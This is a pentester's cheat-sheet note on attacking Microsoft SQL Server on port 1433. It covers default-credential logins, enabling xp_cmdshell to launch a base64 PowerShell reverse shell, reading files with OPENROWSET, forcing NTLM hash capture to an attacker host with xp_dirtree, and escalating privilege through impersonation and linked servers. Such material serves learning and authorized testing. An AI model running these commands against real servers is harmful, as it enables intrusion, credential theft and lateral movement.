---
tags: [service]
---
# 1433 - MSSQL (Microsoft SQL Server)

> A database that can run OS commands (`xp_cmdshell`), read/write files, and relay auth. On Windows boxes it's
> frequently the foothold or the privesc.
> Related: [[135-139-445 - SMB]] · [[Password Attacks MOC]] · [[Windows PrivEsc MOC]] · [[SQL Injection]]

## Why MSSQL is dangerous
It's not just data — MSSQL has built-in features that give **OS-level code execution** (`xp_cmdshell`), file
access, and the ability to authenticate outbound (NTLM relay / hash capture). Get in as a privileged SQL login
and you often get a shell as the service account (frequently high-privileged).

## Connect
```bash
nmap -p1433 -sV --script "ms-sql-info,ms-sql-ntlm-info,ms-sql-empty-password" $IP
# From Linux:
impacket-mssqlclient user:pass@$IP                 # SQL auth
impacket-mssqlclient DOMAIN/user:pass@$IP -windows-auth   # Windows/AD auth
sqsh -S $IP -U sa -P Password123
```
Default creds to try: `sa` with blank / `sa:sa` / app-specific. → [[Service Enumeration Methodology]]

## Code execution: xp_cmdshell
```sql
-- Check/enable it (needs sysadmin):
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';
EXEC xp_cmdshell 'powershell -e <base64 reverse shell>';   -- → [[Reverse and Bind Shells]]
```
You'll land as the SQL service account (e.g. `nt service\mssqlserver` or a domain svc account). Then privesc —
often `SeImpersonatePrivilege` → potato. → [[Token Impersonation and Potatoes]]

## File read / write
```sql
-- Read a file (if permitted):
SELECT * FROM OPENROWSET(BULK 'C:\Windows\win.ini', SINGLE_CLOB) AS x;
-- Write is possible via OLE automation / bcp in some configs.
```

## Hash capture / relay (great in AD)
Force the SQL service to authenticate to *you*, capture/relay its NetNTLM hash:
```sql
EXEC master..xp_dirtree '\\<LHOST>\share';        -- server connects back to your Responder/smbserver
EXEC master..xp_subdirs '\\<LHOST>\share';
```
Catch with `responder -I tun0` or relay with `ntlmrelayx`. → [[AD MOC]] · [[Password Attacks MOC]]

## Privilege chains inside SQL
- **`IMPERSONATE`** — if your login can impersonate another (e.g. `sa`): `EXECUTE AS LOGIN = 'sa';` → become
  sysadmin, then `xp_cmdshell`. Check with `SELECT * FROM sys.server_permissions`.
- **Linked servers** — pivot to *another* SQL server the target trusts: `EXEC ('...') AT [LINKEDSRV];` — can
  chain across hosts, sometimes with higher privilege.

## Also: MSSQL behind a web app = SQL injection
If the box's website talks to MSSQL, `xp_cmdshell` may be reachable via **stacked-query SQLi**. → [[SQL Injection]]

## Pitfalls
- `xp_cmdshell` disabled and you're not sysadmin → look for `IMPERSONATE` or a more privileged login first.
- Forgetting MSSQL can capture hashes — a fast AD win even without sysadmin.
